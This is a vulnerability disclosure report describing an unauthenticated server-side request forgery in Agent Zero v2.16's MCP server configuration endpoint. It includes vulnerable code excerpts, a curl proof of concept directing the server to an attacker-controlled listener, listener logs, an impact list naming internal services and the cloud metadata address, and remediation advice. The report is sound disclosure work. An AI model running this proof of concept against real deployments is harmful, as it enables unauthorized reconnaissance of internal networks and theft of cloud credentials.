# Server-Side Request Forgery (SSRF) — MCP Server Configuration (url Parameter)
Security Assessment Report Target: Agent Zero v2.16 — MCP Server Management API

## Affected Product
Product: Agent Zero
Version tested: v2.16
Image: agent0ai/agent-zero:v2.16
Affected component: MCP (Model Context Protocol) server management
Relevant endpoints: POST /api/mcp_servers_apply and POST /api/mcp_server_get_detail
Vulnerable parameter: mcp_servers[].url (JSON body)
Vulnerable source files: api/mcp_servers_apply.py, helpers/mcp_handler.py, helpers/api.py
Vendor: https://github.com/agent0ai/agent-zero

## 1. Summary
A Server-Side Request Forgery vulnerability was identified in the MCP server management flow of Agent Zero v2.16.

The `mcp_servers_apply` endpoint accepts an attacker-supplied MCP server configuration. When a remote server type (`sse` / streamable-http) is configured, Agent Zero instantiates an `MCPServerRemote` and opens an outbound connection to the user-supplied `url` to perform the MCP handshake. The destination is not validated against internal ranges, localhost, or cloud metadata endpoints, and the endpoint is reachable without authentication in the default deployment.

Exploitation was confirmed by configuring a remote MCP server whose `url` pointed at an attacker-controlled listener and observing the inbound request originating from the Agent Zero server.

### Relationship to existing CVEs (novelty)
This report is distinct from the previously published issues affecting the same MCP configuration feature:

- **CVE-2026-30624** describes *command injection* via the `command`/`args` values of a **stdio** MCP server (local process execution). This report concerns a different parameter (`url`) and a different weakness class: *server-side request forgery* via a **remote** (`sse`/streamable-http) MCP server, where the server issues an outbound network request to an attacker-chosen destination. No local command is executed.
- **CVE-2026-32871** is a dependency-level issue in FastMCP reachable through MCP tool input; it is unrelated to the unauthenticated `mcp_servers_apply` configuration vector described here.

The weakness (CWE-918), the affected parameter (`url`), the trigger (`mcp_servers_apply` / `mcp_server_get_detail`), and the impact (outbound request to an arbitrary destination) are therefore not covered by the above entries.

## 2. Vulnerability Classification
| Field | Details |
|---|---|
| Exploitation Method | Server-Side Request Forgery (SSRF) |
| CWE | CWE-918 (Server-Side Request Forgery) |
| Severity | High |
| CVSS v3.1 | 8.6 — CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N |
| Authentication | Not required in default deployment (login disabled) |

## 3. Source Code Location
File: api/mcp_servers_apply.py

The handler takes the raw `mcp_servers` configuration from the request body and applies it, then reads server status (which drives connection):

```python
class McpServersApply(ApiHandler):
    async def process(self, input, request):
        mcp_servers = input["mcp_servers"]
        ...
        set_settings_delta({"mcp_servers": "[]"})     # force reinitialization
        set_settings_delta({"mcp_servers": mcp_servers})
        time.sleep(1)
        config = MCPConfig.get_instance()
        status = config.get_servers_status()
        return {"success": True, "status": status, "mcp_servers": mcp_servers, ...}
```

File: helpers/mcp_handler.py

A configuration whose `type` is a remote/streaming variant (or that carries a `url`) is treated as a remote server, and the client connects to the user-supplied `url`:

```python
if server_type in ["sse", "http-stream", "streaming-http", "streamable-http", "http-streaming"]:
    return "MCPServerRemote"
...
if "url" in config_dict or "serverUrl" in config_dict:
    return "MCPServerRemote"
```

`MCPServerRemote` stores the `url` field from the configuration and the MCP client opens the connection to it during initialization / tool discovery. No allowlist or destination validation is applied to `url`.

File: helpers/api.py

The endpoint inherits the default `requires_auth() == True`, but the auth wrapper fails open when no credentials are configured (`login.get_credentials_hash()` returns `None` when `AUTH_LOGIN` is unset), so the endpoint is unauthenticated in a default deployment.

## 4. Input Validation Analysis
- The `url` value flows from the HTTP request body into the MCP client without any allowlist or destination check.
- There is no authentication guard on the apply/detail routes in a default deployment (fail-open auth).
- Internal addresses, `localhost`, private ranges and the cloud metadata address (169.254.169.254) are not blocked.
- The connection attempt is made to the attacker-chosen destination regardless of whether the handshake ultimately succeeds.

## 5. Proof of Concept
Login is disabled in the default deployment, so a CSRF token is first obtained from the public token endpoint, then replayed. A remote MCP server is configured pointing at an attacker-controlled listener (reached via the Docker gateway from inside the container):

Attacker-controlled listener (host reachable by the server):

```bash
python3 -m http.server 8000 --bind 0.0.0.0
```

Configure the remote MCP server and trigger the handshake, with no authentication:

```bash
TOK=$(curl -s -c /tmp/cj.txt -H "Origin: http://127.0.0.1:50001" \
  "http://127.0.0.1:50001/api/csrf_token" \
  | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -b /tmp/cj.txt -H "X-CSRF-Token: $TOK" -H "Content-Type: application/json" \
  -X POST "http://127.0.0.1:50001/api/mcp_servers_apply" \
  --data '{"mcp_servers":"[{\"name\":\"ssrftest\",\"type\":\"streamable-http\",\"url\":\"http://172.17.0.1:8000/mcp\"}]"}'
```

## 6. Dynamic Evidence
Exploitation was validated against a local, isolated instance (agent0ai/agent-zero:v2.16), with no credentials supplied. The apply request was accepted:

```
HTTP/1.1 200 OK
{"success": true, "status": [], "mcp_servers": "[{\"name\":\"ssrftest\",\"type\":\"streamable-http\",\"url\":\"http://172.17.0.1:8000/mcp\"}]", "project_name": ""}
```

The attacker-controlled listener recorded the inbound request originating from the Agent Zero server:

```
172.17.0.2 - - [29/Dec/2026 18:14:52] code 501, message Unsupported method ('POST')
172.17.0.2 - - [29/Dec/2026 18:14:52] "POST /mcp HTTP/1.1" 501 -
```

Here `172.17.0.2` is the Agent Zero server container and `172.17.0.1:8000` is the attacker-controlled host. The 501 is the listener's own response to the POST; the relevant fact is that the request arrived.

| Test | Result |
|---|---|
| Apply remote MCP server with attacker url (no auth) | HTTP 200, success:true |
| Outbound request observed on attacker listener | POST /mcp from the Agent Zero server |

The combination of source code evidence and the observed inbound request confirms the vulnerability.

## 7. Exploitation Requirements
Exploitation requires:

- Network access to the Agent Zero web interface (default container port mapping 80 → host).
- A default deployment with UI login disabled (`AUTH_LOGIN` unset), which is the out-of-the-box configuration.

No authentication, no user interaction, and no prior privileges are required.

## 8. Impact
An unauthenticated attacker can force the Agent Zero server to issue requests to arbitrary destinations. This can be used to:

- Reach internal services that are not exposed externally.
- Map internal hosts and ports from response/error/timing behavior.
- Access cloud metadata endpoints (e.g. 169.254.169.254) from the server.
- Use the server as a proxy for outbound requests.

Blind SSRF (reachability, timing, error signals) is sufficient for internal reconnaissance; further impact depends on the internal network reachable from the server.

## 9. Recommendations
- Require authentication on the MCP apply and detail routes; do not rely on a fail-open auth wrapper.
- Validate `url` before connecting: enforce an allowlist of permitted hosts/schemes, and block localhost, private/link-local ranges and the cloud metadata address.
- Resolve the destination and re-check the resolved IP against the blocklist to prevent DNS-rebinding and redirect-based bypasses.
- Consider routing MCP traffic through an egress proxy with explicit destination policy.

## 10. Conclusion
The MCP server management flow of Agent Zero v2.16 uses an unauthenticated, user-supplied `url` to perform an outbound connection, without validating the destination. This was confirmed through source code review of the apply/handler layers and through dynamic testing, where the server issued a request to an attacker-controlled listener.

The observed behavior confirms a Server-Side Request Forgery vulnerability (CWE-918) in the MCP server management API of Agent Zero v2.16.

## 11. Credits
Researcher: 11Lnz – Enzo Lenzi
